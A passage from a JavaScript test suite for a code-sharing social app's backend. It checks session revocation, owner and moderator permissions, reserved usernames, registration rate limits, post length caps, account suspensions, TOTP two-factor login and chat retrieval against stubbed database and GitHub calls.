    if (sql.startsWith("UPDATE users SET token_version")) return { write: true };
    return null;
  });
  try {
    const response = await logout(LINK_ENV, { token: sessionToken(7, undefined, 1) });
    assert.equal(response.status, 200);
    assert.ok(
      stub.writes.some((write) => write.sql.includes("token_version = token_version + 1")),
      "logout revokes the session generation",
    );
  } finally {
    stub.restore();
  }
});

test("a token minted before a revocation is rejected", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM users WHERE id = ?")) {
      return { cols: USER_COLUMNS, rows: [userRowCells({ id: 7, token_version: 2 })] };
    }
    return null;
  });
  try {
    const response = await pinPost(LINK_ENV, {
      token: sessionToken(7, undefined, 1),
      post_id: 3,
    });
    assert.equal(response.status, 401);
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("bootstrap_owner grants [owner] only with the configured secret", async () => {
  let isOwner = 0;
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM users WHERE id = ?")) {
      return { cols: USER_COLUMNS, rows: [userRowCells({ id: 7, is_owner: isOwner })] };
    }
    if (sql.startsWith("UPDATE users SET is_owner")) {
      isOwner = 1;
      return { write: true };
    }
    return null;
  });
  const env = { ...LINK_ENV, ENAID_OWNER_BOOTSTRAP: "sesame" };
  try {
    const denied = await bootstrapOwner(env, {
      token: sessionToken(7),
      bootstrap: "wrong",
    });
    assert.equal(denied.status, 403);
    assert.equal(isOwner, 0);

    const response = await bootstrapOwner(env, {
      token: sessionToken(7),
      bootstrap: "sesame",
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.user.is_owner, 1);
  } finally {
    stub.restore();
  }
});

test("a [mod] cannot lift a ban the [owner] issued", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM users WHERE id = ?")) {
      return {
        cols: USER_COLUMNS,
        rows: [userRowCells({ id: 7, is_mod: 1, is_owner: 0 })],
      };
    }
    if (sql.startsWith("SELECT banned_by FROM banned_usernames")) {
      return { cols: ["banned_by"], rows: [[textCell("owner")]] };
    }
    return null;
  });
  try {
    const response = await unbanUsername(LINK_ENV, {
      token: sessionToken(7),
      username: "hexwitch",
    });
    const data = await response.json();
    assert.equal(response.status, 403);
    assert.equal(data.error, "only an [owner] can lift an owner ban");
    assert.ok(!stub.writes.some((write) => write.sql.startsWith("DELETE")));
  } finally {
    stub.restore();
  }
});

test("a no-op write does not bump the shared version", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("FROM users WHERE id = ?")) {
      return { cols: USER_COLUMNS, rows: [userRowCells({ id: 7 })] };
    }
    return null; // the UPDATE matches nothing: nothing was marked read
  });
  try {
    const response = await markDmsRead(LINK_ENV, { token: sessionToken(7) });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.marked, 0);
    assert.equal(stub.writes.length, 0);
    assert.ok(
      !stub.writes.some((write) => write.sql.includes("INSERT INTO state_meta")),
      "a no-op write leaves the cache generation alone",
    );
  } finally {
    stub.restore();
  }
});

// ------------------------------------------------------- anti-squatting

/**
 * Stub Turso and GitHub for registration attempts: new passcode accounts and
 * github logins both insert a row, and the id lookup returns it again.
 */
function squatStub({ githubId = 555, login = "admin" } = {}) {
  const previous = globalThis.fetch;
  const inserts = [];
  const registrations = new Map();
  globalThis.fetch = async (url, init) => {
    if (String(url) === BLANKET_LIST || String(url) === STANDALONE_LIST) {
      return new Response("", { status: 200 });
    }
    if (String(url) === "https://api.github.com/user") {
      return new Response(JSON.stringify({ id: githubId, login }), {
        status: 200,
        headers: { "content-type": "application/json" },
      });
    }
    assert.match(String(url), /\/v2\/pipeline$/);
    const requests = JSON.parse(init.body).requests;
    const results = requests.map((request) => {
      if (request.type !== "execute") return okResult();
      const sql = request.stmt.sql;
      if (sql === "BEGIN" || sql === "COMMIT") return okResult();
      const args = (request.stmt.args || []).map((cell) => cell.value ?? null);
      if (sql.includes("FROM banned_usernames")) return okResult(["username"], []);
      // the daily cap is counted from the database, one count per address, so
      // the stub keeps the rows the relay itself would have written. This is
      // matched before the INSERT below, whose guard subquery reads the table.
      if (sql.startsWith("SELECT COUNT(*) AS total, MIN(created_at) AS oldest")) {
        const ip = String(args[0] ?? "");
        return okResult(
          ["total", "oldest"],
          [
            [
              intCell(registrations.get(ip) || 0),
              intCell(Math.floor(Date.now() / 1000)),
            ],
          ],
        );
      }
      if (sql.startsWith("INSERT INTO registration_log")) {
        const ip = String(args[0] ?? "");
        registrations.set(ip, (registrations.get(ip) || 0) + 1);
        return okResult();
      }
      if (sql.includes("FROM users WHERE username = ?")) {
        return okResult(USER_COLUMNS, []);
      }
      if (sql.includes("FROM users WHERE github_id = ?")) {
        return okResult(USER_COLUMNS, []);
      }
      if (sql.startsWith("INSERT INTO users")) {
        const record = {
          id: 101 + inserts.length,
          username: args[0],
          is_owner: Number(args[5] || 0),
          github_id: args[6] == null ? null : Number(args[6]),
          github_login: args[7] || "",
        };
        inserts.push(record);
        return {
          type: "ok",
          response: {
            result: {
              cols: [],
              rows: [],
              affected_row_count: 1,
              last_insert_rowid: record.id,
            },
          },
        };
      }
      if (sql.includes("FROM users WHERE id = ?")) {
        const id = Number(args[0] || 0);
        const record =
          inserts.find((row) => row.id === id) ||
          { id, username: "newbie", is_owner: 0, github_id: null, github_login: "" };
        return okResult(USER_COLUMNS, [
          userRowCells({
            id: record.id,
            username: record.username,
            is_owner: record.is_owner,
            github_id: record.github_id,
            github_login: record.github_login,
          }),
        ]);
      }
      return okResult();
    });
    return new Response(JSON.stringify({ results }), {
      status: 200,
      headers: { "content-type": "application/json" },
    });
  };
  return { inserts, restore: () => (globalThis.fetch = previous) };
}

test("reserved staff handles cannot register by passcode", async () => {
  const stub = squatStub();
  try {
    for (const handle of [
      "admin",
      "administrator",
      "mod",
      "moderator",
      "owner",
      "staff",
      "system",
      "root",
      "support",
      "enaid",
      "official",
      "bot",
      "null",
      "undefined",
    ]) {
      const response = await loginOrRegister(LINK_ENV, {
        username: handle,
        passcode: "secret1",
      });
      const data = await response.json();
      assert.equal(response.status, 400);
      assert.equal(data.ok, false);
      assert.equal(data.code, "reserved");
      assert.equal(data.error, "That username is reserved.");
    }
    assert.equal(stub.inserts.length, 0);
  } finally {
    stub.restore();
  }
});

test("reserved handles cannot register through github", async () => {
  const stub = squatStub({ login: "Admin" });
  const request = { headers: { get: () => "203.0.113.61" } };
  try {
    const response = await githubLogin(
      LINK_ENV,
      { access_token: "gho_test_token" },
      request,
    );
    const data = await response.json();
    assert.equal(response.status, 400);
    assert.equal(data.code, "reserved");
    assert.equal(data.error, "That username is reserved.");
    assert.equal(stub.inserts.length, 0);
  } finally {
    stub.restore();
  }
});

test("the owner github account may hold a reserved handle", async () => {
  const stub = squatStub({ githubId: 4242, login: "admin" });
  const env = { ...LINK_ENV, ENAID_OWNER_GITHUB_ID: "4242" };
  const request = { headers: { get: () => "203.0.113.62" } };
  try {
    const response = await githubLogin(
      env,
      { access_token: "gho_test_token" },
      request,
    );
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.user.username, "admin");
    assert.equal(stub.inserts.length, 1);
  } finally {
    stub.restore();
  }
});

test("one network address gets three accounts a day, not four", async () => {
  const stub = squatStub({ login: "someone" });
  const from = (ip, username) =>
    new Request("https://relay.test/", {
      method: "POST",
      headers: { "content-type": "application/json", "cf-connecting-ip": ip },
      body: JSON.stringify({
        action: "login_or_register",
        username,
        passcode: "secret1",
      }),
    });
  const ip = "203.0.113.210";
  try {
    for (const name of ["alphaone", "betatwo", "gammatri"]) {
      const response = await worker.fetch(from(ip, name), LINK_ENV);
      assert.equal(response.status, 200);
    }

    const blocked = await worker.fetch(from(ip, "deltfour"), LINK_ENV);
    const data = await blocked.json();
    assert.equal(blocked.status, 429);
    assert.equal(data.ok, false);
    assert.equal(data.code, "rate_limited");
    assert.equal(
      data.error,
      "Too many accounts created from this network. Try again tomorrow.",
    );
    assert.ok(Number(blocked.headers.get("retry-after")) >= 1);
    assert.equal(stub.inserts.length, 3);

    // the cap is per network, so a different address keeps its own allowance
    const elsewhere = await worker.fetch(from("203.0.113.211", "epsilon"), LINK_ENV);
    assert.equal(elsewhere.status, 200);
    assert.equal(stub.inserts.length, 4);
  } finally {
    stub.restore();
  }
});

test("early needs a linked github account", () => {
  assert.ok(!computeBadges(operator({ id: 25 })).includes("early"));
  assert.ok(
    computeBadges(operator({ id: 25, github_id: 9 })).includes("early"),
  );
  assert.ok(isReservedHandle("Admin"));
  assert.ok(!isReservedHandle("alice"));
});

// ---------------------------------------------------------- post payloads

// A cold session for payload tests only. Each caller gets its own id, so the
// per-user post rate limit is never shared with the cases above.
function payloadStub(id) {
  return tursoStub((sql, args) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return meRow({ id: Number(args[0]), username: `payload${id}` });
    }
    if (sql.startsWith("INSERT INTO posts")) return { write: true };
    return null;
  });
}

const postWrites = (stub) =>
  stub.writes.filter((entry) => entry.sql.includes("INSERT INTO posts"));

test("a program post may carry the full 16,000 characters", async () => {
  const stub = payloadStub(61);
  try {
    const response = await createPost(LINK_ENV, {
      token: sessionToken(61),
      caption: "one file",
      code_snippet: "#".repeat(16000),
      language: "python",
    });
    assert.equal(response.status, 200);
    const writes = postWrites(stub);
    assert.equal(writes.length, 1);
    assert.equal(writes[0].args[2].length, 16000);
  } finally {
    stub.restore();
  }
});

test("a program post above the cap is refused before any write", async () => {
  const stub = payloadStub(62);
  try {
    const response = await createPost(LINK_ENV, {
      token: sessionToken(62),
      caption: "too big",
      code_snippet: "x".repeat(16001),
      language: "python",
    });
    const data = await response.json();
    assert.equal(response.status, 400);
    assert.equal(data.ok, false);
    assert.equal(data.error, "Post exceeds maximum length (16,000 chars)");
    assert.equal(postWrites(stub).length, 0, "an oversized post is never written");
  } finally {
    stub.restore();
  }
});

test("a random post keeps its shorter 2,000 character ceiling", async () => {
  const stub = payloadStub(63);
  try {
    const short = await createPost(LINK_ENV, {
      token: sessionToken(63),
      caption: "note",
      code_snippet: "y".repeat(2000),
      language: "random",
    });
    assert.equal(short.status, 200);

    const big = await createPost(LINK_ENV, {
      token: sessionToken(63),
      caption: "note",
      code_snippet: "y".repeat(2001),
      language: "random",
    });
    const data = await big.json();
    assert.equal(big.status, 400);
    assert.equal(data.error, "Post exceeds maximum length (2,000 chars)");
    assert.equal(postWrites(stub).length, 1, "only the accepted post is stored");
  } finally {
    stub.restore();
  }
});

// ------------------------------------------------------------- suspensions

const unixNow = () => Math.floor(Date.now() / 1000);

// The client row carries the mute columns the schema now defaults, so one
// helper serves both the gated and the expired cases.
function suspendRow({
  id = 3,
  username = "crt_kid",
  is_owner = 0,
  is_mod = 0,
  suspended_until = 0,
  suspend_reason = "",
} = {}) {
  return {
    cols: [
      "id",
      "username",
      "is_owner",
      "is_mod",
      "token_version",
      "github_id",
      "extra_badges",
      "suspended_until",
      "suspend_reason",
    ],
    rows: [
      [
        intCell(id),
        textCell(username),
        intCell(is_owner),
        intCell(is_mod),
        intCell(0),
        intCell(0),
        textCell(""),
        intCell(suspended_until),
        textCell(suspend_reason),
      ],
    ],
  };
}

/** A stub whose caller is one suspended row and whose posts insert cleanly. */
function stubSuspended(fields = {}, extra) {
  return tursoStub((sql, args) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return suspendRow({ ...fields, id: Number(args[0]) });
    }
    if (extra) {
      const result = extra(sql, args);
      if (result) return result;
    }
    if (sql.startsWith("INSERT INTO posts")) return { write: true };
    return null;
  });
}

const SUSPENDED_ERROR = /^Account suspended \(.+ left\): spam$/;

test("a suspended operator cannot post, reply, dm, or edit anything", async () => {
  const stub = stubSuspended({
    suspended_until: unixNow() + 3600,
    suspend_reason: "spam",
  });
  try {
    const calls = [
      createPost(LINK_ENV, {
        token: sessionToken(3),
        caption: "hello",
        code_snippet: "print(1)",
        language: "python",
      }),
      createReply(LINK_ENV, {
        token: sessionToken(3),
        post_id: 1,
        body: "hello",
      }),
      sendDm(LINK_ENV, {
        token: sessionToken(3),
        recipient_id: 2,
        body: "hello",
      }),
      updateProfile(LINK_ENV, {
        token: sessionToken(3),
        bio: "new bio",
        ascii_avatar: "",
        accent_color: "#7bd88f",
      }),
      toggleFriend(LINK_ENV, { token: sessionToken(3), target_id: 2 }),
    ];
    for (const response of await Promise.all(calls)) {
      const data = await response.json();
      assert.equal(response.status, 403);
      assert.equal(data.ok, false);
      assert.equal(data.code, "suspended");
      assert.match(data.error, SUSPENDED_ERROR);
    }
    assert.equal(
      stub.writes.filter((entry) => entry.sql.startsWith("INSERT INTO posts"))
        .length,
      0,
      "a suspended operator writes nothing",
    );
  } finally {
    stub.restore();
  }
});

test("an expired suspension unlocks the account on its own", async () => {
  const stub = stubSuspended({
    suspended_until: unixNow() - 1,
    suspend_reason: "spam",
  });
  try {
    const response = await createPost(LINK_ENV, {
      token: sessionToken(3),
      caption: "back",
      code_snippet: "print(1)",
      language: "python",
    });
    assert.equal(response.status, 200);
    assert.equal(
      stub.writes.filter((entry) => entry.sql.startsWith("INSERT INTO posts"))
        .length,
      1,
    );
  } finally {
    stub.restore();
  }
});

test("a moderator suspends a handle for a set number of minutes", async () => {
  const stub = stubModRows(
    { "1": { id: 1, username: "orparton", is_owner: 1 } },
    (sql) => {
      if (sql.startsWith("SELECT id, username, is_owner, is_mod")) {
        return {
          cols: ["id", "username", "is_owner", "is_mod"],
          rows: [[intCell(3), textCell("crt_kid"), intCell(0), intCell(0)]],
        };
      }
      if (sql.startsWith("UPDATE users SET suspended_until")) {
        return { write: true };
      }
      return null;
    },
  );
  try {
    const before = unixNow();
    const response = await suspendUser(LINK_ENV, {
      token: sessionToken(1),
      username: "@Crt_Kid",
      duration_minutes: 1440,
      reason: "spam in the feed",
    });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.equal(data.ok, true);
    assert.equal(data.username, "crt_kid");
    assert.equal(data.duration_minutes, 1440);
    assert.ok(data.suspended_until >= before + 1440 * 60);
    assert.ok(data.suspended_until <= unixNow() + 1440 * 60);

    const write = stub.writes.find((entry) =>
      entry.sql.startsWith("UPDATE users SET suspended_until"),
    );
    assert.ok(write, "the suspension is written");
    // the pipeline encodes numbers as integer cells, so compare values
    assert.equal(write.args[1], "spam in the feed");
    assert.equal(Number(write.args[2]), 3);
    assert.equal(
      Number(write.args[0]),
      data.suspended_until,
      "the stored expiry is the one returned",
    );
    assert.ok(
      !stub.writes.some((entry) => entry.sql.includes("banned_usernames")),
      "a suspension never reaches the Wall of Shame",
    );
  } finally {
    stub.restore();
  }
});

test("suspension durations are positive and capped at a year", async () => {
  const stub = stubModRows(
    { "1": { id: 1, username: "orparton", is_owner: 1 } },
    (sql) => {
      if (sql.startsWith("SELECT id, username, is_owner, is_mod")) {
        return {
          cols: ["id", "username", "is_owner", "is_mod"],
          rows: [[intCell(3), textCell("crt_kid"), intCell(0), intCell(0)]],
        };
      }
      return null;
    },
  );
  try {
    for (const duration of [0, -5, 1.5, 525601, "soon"]) {
      const response = await suspendUser(LINK_ENV, {
        token: sessionToken(1),
        username: "crt_kid",
        duration_minutes: duration,
        reason: "spam",
      });
      assert.equal(response.status, 400, `duration ${duration}`);
      assert.equal(stub.writes.length, 0);
    }
  } finally {
    stub.restore();
  }
});

test("a [mod] cannot suspend the [owner], a peer, or themselves", async () => {
  let target = { id: 3, username: "crt_kid", is_owner: 0, is_mod: 0 };
  const stub = stubModRows(
    {
      "1": { id: 1, username: "orparton", is_owner: 1 },
      "7": { id: 7, username: "hexwitch", is_mod: 1 },
    },
    (sql) => {
      if (sql.startsWith("SELECT id, username, is_owner, is_mod")) {
        return {
          cols: ["id", "username", "is_owner", "is_mod"],
          rows: [
            [
              intCell(target.id),
              textCell(target.username),
              intCell(target.is_owner),
              intCell(target.is_mod),
            ],
          ],
        };
      }
      if (sql.startsWith("UPDATE users SET suspended_until")) {
        return { write: true };
      }
      return null;
    },
  );
  try {
    // a [mod] may not touch the [owner]
    target = { id: 1, username: "orparton", is_owner: 1, is_mod: 0 };
    let response = await suspendUser(LINK_ENV, {
      token: sessionToken(7),
      username: "orparton",
      duration_minutes: 60,
      reason: "nope",
    });
    assert.equal(response.status, 403);
    assert.equal((await response.json()).error, "cannot suspend the [owner] account");

    // nor another [mod]
    target = { id: 8, username: "tty_wizard", is_owner: 0, is_mod: 1 };
    response = await suspendUser(LINK_ENV, {
      token: sessionToken(7),
      username: "tty_wizard",
      duration_minutes: 60,
      reason: "peer pressure",
    });
    assert.equal(response.status, 403);
    assert.equal(
      (await response.json()).error,
      "a [mod] cannot suspend another [mod]",
    );

    // nor themselves
    target = { id: 7, username: "hexwitch", is_owner: 0, is_mod: 1 };
    response = await suspendUser(LINK_ENV, {
      token: sessionToken(7),
      username: "hexwitch",
      duration_minutes: 60,
      reason: "self",
    });
    assert.equal(response.status, 403);
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("an ordinary member cannot suspend anyone", async () => {
  const stub = stubModRows({ "9": { id: 9, username: "crt_kid" } });
  try {
    const response = await suspendUser(LINK_ENV, {
      token: sessionToken(9),
      username: "hexwitch",
      duration_minutes: 60,
      reason: "nope",
    });
    assert.equal(response.status, 403);
    assert.equal(
      (await response.json()).error,
      "only an [owner] or [mod] can suspend a user",
    );
    assert.equal(stub.writes.length, 0);
  } finally {
    stub.restore();
  }
});

test("unsuspend lifts the mute early and refuses a clean handle", async () => {
  let suspended = unixNow() + 600;
  const stub = stubModRows(
    { "1": { id: 1, username: "orparton", is_owner: 1 } },
    (sql) => {
      if (sql.startsWith("SELECT id, username, suspended_until FROM users")) {
        return {
          cols: ["id", "username", "suspended_until"],
          rows: [[intCell(3), textCell("crt_kid"), intCell(suspended)]],
        };
      }
      if (sql.startsWith("UPDATE users SET suspended_until = 0")) {
        suspended = 0;
        return { write: true };
      }
      return null;
    },
  );
  try {
    const response = await unsuspendUser(LINK_ENV, {
      token: sessionToken(1),
      username: "@crt_kid",
    });
    assert.equal(response.status, 200);
    assert.equal((await response.json()).username, "crt_kid");

    const again = await unsuspendUser(LINK_ENV, {
      token: sessionToken(1),
      username: "crt_kid",
    });
    assert.equal(again.status, 404);
    assert.equal((await again.json()).error, "that operator is not suspended");
  } finally {
    stub.restore();
  }
});

test("get_state carries the caller's suspension and a moderator's list", async () => {
  const row = suspendRow({
    id: 1,
    username: "orparton",
    is_owner: 1,
    suspended_until: unixNow() + 600,
    suspend_reason: "cooling off",
  });
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") return row;
    if (sql.startsWith("SELECT version FROM state_meta")) {
      return { cols: ["version"], rows: [[intCell(1)]] };
    }
    if (sql.startsWith("SELECT username FROM banned_usernames")) {
      return { cols: ["username"], rows: [[textCell("badactor")]] };
    }
    if (sql.startsWith("SELECT username, suspended_until, suspend_reason FROM users")) {
      return {
        cols: ["username", "suspended_until", "suspend_reason"],
        rows: [
          [textCell("tty_wizard"), intCell(unixNow() + 60), textCell("cooling off")],
        ],
      };
    }
    return null;
  });
  try {
    const response = await getState(LINK_ENV, { token: sessionToken(1) });
    const data = await response.json();
    assert.equal(response.status, 200);
    assert.ok(data.me.suspended_until > unixNow());
    assert.equal(data.me.suspend_reason, "cooling off");
    assert.equal(data.banned_usernames.length, 1);
    assert.equal(data.suspended_users.length, 1);
    assert.equal(data.suspended_users[0].username, "tty_wizard");
    assert.equal(data.suspended_users[0].suspend_reason, "cooling off");
  } finally {
    stub.restore();
  }
});

test("an ordinary member's get_state hides other suspensions", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return suspendRow({ id: 3, username: "crt_kid" });
    }
    if (sql.startsWith("SELECT version FROM state_meta")) {
      return { cols: ["version"], rows: [[intCell(1)]] };
    }
    return null;
  });
  try {
    const data = await (await getState(LINK_ENV, { token: sessionToken(3) })).json();
    assert.equal(data.ok, true);
    assert.equal(data.suspended_users, undefined);
    assert.equal(data.banned_usernames, undefined);
  } finally {
    stub.restore();
  }
});

test("a public user never carries the suspension columns", async () => {
  const stub = tursoStub((sql) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return suspendRow({
        id: 3,
        suspended_until: unixNow() + 600,
        suspend_reason: "spam",
      });
    }
    if (sql.startsWith("SELECT version FROM state_meta")) {
      return { cols: ["version"], rows: [[intCell(1)]] };
    }
    if (sql.includes("FROM users ORDER BY")) {
      return suspendRow({
        id: 3,
        suspended_until: unixNow() + 600,
        suspend_reason: "spam",
      });
    }
    return null;
  });
  try {
    const data = await (await getState(LINK_ENV, { token: sessionToken(3) })).json();
    const peer = data.users.find((user) => user.username === "crt_kid");
    assert.ok(peer);
    assert.equal("suspended_until" in peer, false);
    assert.equal("suspend_reason" in peer, false);
  } finally {
    stub.restore();
  }
});

// ---------------------------------------------------------------- two-factor
// RFC 6238's Appendix B seed, base32 without padding.
const TOTP_SECRET = "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ";

const TOTP_COLUMNS = [
  "id",
  "username",
  "passcode_hash",
  "is_owner",
  "github_id",
  "github_login",
  "github_only",
  "extra_badges",
  "is_mod",
  "token_version",
  "totp_secret",
  "totp_enabled",
  "totp_backup_hashes",
  "totp_last_step",
];

function totpCells(state = {}) {
  return [
    intCell(7),
    textCell("hexwitch"),
    textCell(state.passcodeHash || ""),
    intCell(0),
    nullCell(),
    textCell(""),
    intCell(0),
    textCell(""),
    intCell(0),
    intCell(0),
    textCell(state.secret || TOTP_SECRET),
    intCell(state.enabled ?? 1),
    textCell(state.backupHashes || ""),
    intCell(state.lastStep || 0),
  ];
}

/** Stub Turso for one 2fa account, recording the writes it makes. */
function stubTwoFactor(state) {
  return tursoStub((sql, args) => {
    if (sql.includes("FROM banned_usernames")) {
      return { cols: ["username"], rows: [] };
    }
    if (sql.includes("FROM users WHERE username = ? COLLATE NOCASE")) {
      return { cols: TOTP_COLUMNS, rows: [totpCells(state)] };
    }
    if (sql.includes("FROM users WHERE id = ?")) {
      return { cols: TOTP_COLUMNS, rows: [totpCells(state)] };
    }
    if (sql.startsWith("UPDATE users SET totp_last_step")) {
      state.lastStep = Number(args[0]);
      return { write: true };
    }
    if (sql.startsWith("UPDATE users SET totp_backup_hashes")) {
      state.backupHashes = String(args[0] ?? "");
      return { write: true };
    }
    if (sql.startsWith("UPDATE users SET totp_enabled = 1")) {
      state.enabled = 1;
      state.backupHashes = String(args[0] ?? "");
      return { write: true };
    }
    if (sql.includes("SET totp_secret = ''")) {
      state.enabled = 0;
      state.backupHashes = "";
      state.lastStep = 0;
      return { write: true };
    }
    if (sql.startsWith("UPDATE users")) return { write: true };
    return null;
  });
}

/** One login attempt from a single client IP. */
function twoFactorLogin(ip, extra = {}) {
  return worker.fetch(
    new Request("https://relay.test/", {
      method: "POST",
      headers: { "content-type": "application/json", "cf-connecting-ip": ip },
      body: JSON.stringify({
        action: "login_or_register",
        username: "hexwitch",
        passcode: "secret1",
        ...extra,
      }),
    }),
    LINK_ENV,
  );
}

/** One authenticated 2fa action from the signed-in row. */
function twoFactorAction(ip, action, extra = {}) {
  return worker.fetch(
    new Request("https://relay.test/", {
      method: "POST",
      headers: { "content-type": "application/json", "cf-connecting-ip": ip },
      body: JSON.stringify({ action, token: sessionToken(7), ...extra }),
    }),
    LINK_ENV,
  );
}

test("totp codes match the RFC 6238 vectors", async () => {
  const vectors = [
    [59, "287082"],
    [1111111109, "081804"],
    [1111111111, "050471"],
    [1234567890, "005924"],
    [2000000000, "279037"],
    [20000000000, "353130"],
  ];
  for (const [moment, expected] of vectors) {
    assert.equal(await totpCode(TOTP_SECRET, Math.floor(moment / 30)), expected);
  }
});

test("a used totp step can never be replayed, and one drift step still works", async () => {
  const current = await totpCode(TOTP_SECRET, 700);
  assert.equal(await verifyTotp(TOTP_SECRET, current, 0, 700), 700);
  assert.equal(await verifyTotp(TOTP_SECRET, current, 700, 700), null);
  assert.equal(await verifyTotp(TOTP_SECRET, await totpCode(TOTP_SECRET, 699), 0, 700), 699);
  assert.equal(await verifyTotp(TOTP_SECRET, await totpCode(TOTP_SECRET, 698), 0, 700), null);
});

test("backup codes are eight characters and are spent exactly once", async () => {
  const codes = totpBackupCodes(2);
  assert.equal(codes.length, 2);
  for (const code of codes) {
    assert.match(code, /^[23456789abcdefghjkmnpqrstuvwxyz]{8}$/);
  }
  const stored = `${await hashBackupCode(codes[0])},${await hashBackupCode(codes[1])}`;
  const left = await consumeBackupCode(stored, codes[0].toUpperCase());
  assert.equal(left, await hashBackupCode(codes[1]));
  assert.equal(await consumeBackupCode(left, codes[0]), null);
});

test("2fa login holds the session until a code proves the app", async () => {
  const state = { passcodeHash: await hashPasscode("secret1"), lastStep: 0 };
  const stub = stubTwoFactor(state);
  const step = Math.floor(Date.now() / 1000 / 30);
  const current = await totpCode(TOTP_SECRET, step);
  const wrong = current === "000000" ? "111111" : "000000";
  const ip = "203.0.113.41";
  try {
    const gated = await twoFactorLogin(ip);
    assert.equal(gated.status, 200);
    const gatedBody = await gated.json();
    assert.equal(gatedBody.requires_2fa, true);
    assert.equal(gatedBody.token, undefined);

    const rejected = await twoFactorLogin(ip, { totp_code: wrong });
    assert.equal(rejected.status, 401);
    assert.equal((await rejected.json()).code, "auth");
    assert.equal(state.lastStep, 0);

    const signed = await twoFactorLogin(ip, { totp_code: current });
    assert.equal(signed.status, 200);
    const body = await signed.json();
    assert.equal(typeof body.token, "string");
    assert.equal(body.user.totp_enabled, 1);
    assert.equal("totp_secret" in body.user, false);
    assert.equal("totp_backup_hashes" in body.user, false);
    assert.ok(state.lastStep >= step);

    // the same code is spent: it cannot sign in a second time
    const replay = await twoFactorLogin(ip, { totp_code: current });
    assert.equal(replay.status, 401);
  } finally {
    stub.restore();
  }
});

test("a backup code signs in once and is deleted from the row", async () => {
  const backup = totpBackupCodes(1)[0];
  const state = {
    passcodeHash: await hashPasscode("secret1"),
    lastStep: 0,
    backupHashes: await hashBackupCode(backup),
  };
  const stub = stubTwoFactor(state);
  const ip = "203.0.113.42";
  try {
    const signed = await twoFactorLogin(ip, { totp_code: backup.toUpperCase() });
    assert.equal(signed.status, 200);
    assert.equal(state.backupHashes, "");

    const again = await twoFactorLogin(ip, { totp_code: backup });
    assert.equal(again.status, 401);
  } finally {
    stub.restore();
  }
});

test("begin_totp_setup mints a 32-character base32 secret and its uri", async () => {
  const state = {
    passcodeHash: await hashPasscode("secret1"),
    enabled: 0,
    secret: "",
  };
  const stub = stubTwoFactor(state);
  try {
    // starting 2fa changes how the account opens: a bare token is refused
    const denied = await twoFactorAction("203.0.113.43", "begin_totp_setup");
    assert.equal(denied.status, 403);
    assert.equal((await denied.json()).code, "auth");

    const response = await twoFactorAction("203.0.113.43", "begin_totp_setup", {
      passcode: "secret1",
    });
    assert.equal(response.status, 200);
    const body = await response.json();
    assert.match(body.secret, /^[A-Z2-7]{32}$/);
    assert.equal(
      body.otpauth_uri,
      `otpauth://totp/enaid:@hexwitch?secret=${body.secret}&issuer=enaid`,
    );
  } finally {
    stub.restore();
  }
});

test("disable_totp refuses a wrong code and clears the row with a right one", async () => {
  const state = { passcodeHash: "x", enabled: 1, lastStep: 0, backupHashes: "deadbeef" };
  const stub = stubTwoFactor(state);
  const step = Math.floor(Date.now() / 1000 / 30);
  const current = await totpCode(TOTP_SECRET, step);
  const ip = "203.0.113.44";
  try {
    const rejected = await twoFactorAction(ip, "disable_totp", { code: "000000" });
    assert.equal(rejected.status, 401);
    assert.equal(state.enabled, 1);

    const disabled = await twoFactorAction(ip, "disable_totp", { code: current });
    assert.equal(disabled.status, 200);
    assert.equal((await disabled.json()).totp_enabled, 0);
    assert.equal(state.enabled, 0);
    assert.equal(state.backupHashes, "");
  } finally {
    stub.restore();
  }
});

// ---------------------------------------------------------------------- chat

const CHAT_COLUMNS = [
  "id",
  "user_id",
  "username",
  "role",
  "body",
  "is_action",
  "created_at",
];

const chatRowCells = ({
  id = 1,
  user_id = 1,
  username = "hexwitch",
  role = "user",
  body = "hello room",
  is_action = 0,
  created_at = "2026-12-14 10:00",
} = {}) => [
  intCell(id),
  intCell(user_id),
  textCell(username),
  textCell(role),
  textCell(body),
  intCell(is_action),
  textCell(created_at),
];

/** A signed-in row whose id matches the session token, plus chat writes. */
function chatStub(fields = {}, extra = () => null) {
  return tursoStub((sql, args) => {
    if (sql === "SELECT * FROM users WHERE id = ?") {
      return { cols: USER_COLUMNS, rows: [userRowCells(fields)] };
    }
    if (sql.startsWith("INSERT INTO chat_messages")) {
      return { write: true, lastInsertRowId: 77 };
    }
    if (
      sql.startsWith("DELETE FROM chat_messages") ||
      sql.startsWith("UPDATE state_meta") ||
      sql.startsWith("UPDATE users SET last_seen_at") ||
      sql.includes("INSERT INTO mod_audit")
    ) {
      return { write: true, affected: 1 };
    }
    return extra(sql, args);
  });
}

test("get_chat returns the newest window oldest-first with live presence", async () => {
  const stub = tursoStub((sql) => {
    if (sql.includes("SELECT * FROM chat_messages ORDER BY id DESC")) {
      return {
        cols: CHAT_COLUMNS,
        rows: [
          chatRowCells({ id: 2, body: "second" }),
          chatRowCells({ id: 1, body: "first" }),
        ],
      };
    }
    if (sql.includes("is_owner, is_mod FROM users")) {
      return {
        cols: ["id", "username", "is_owner", "is_mod"],
        rows: [
          [intCell(1), textCell("hexwitch"), intCell(0), intCell(1)],
          [intCell(2), textCell("crt_kid"), intCell(0), intCell(0)],
        ],
      };
    }
    if (sql.includes("MIN(id)")) {
      return { cols: ["oldest", "newest"], rows: [[intCell(1), intCell(2)]] };
    }
    return null;
  });
  try {
    const response = await getChat(LINK_ENV, {});
    const data = await response.json();
    assert.equal(response.status, 200);
    // the LIMIT read the newest rows, and the answer is oldest-to-newest
    assert.deepEqual(
      data.messages.map((message) => message.id),
      [1, 2],
    );
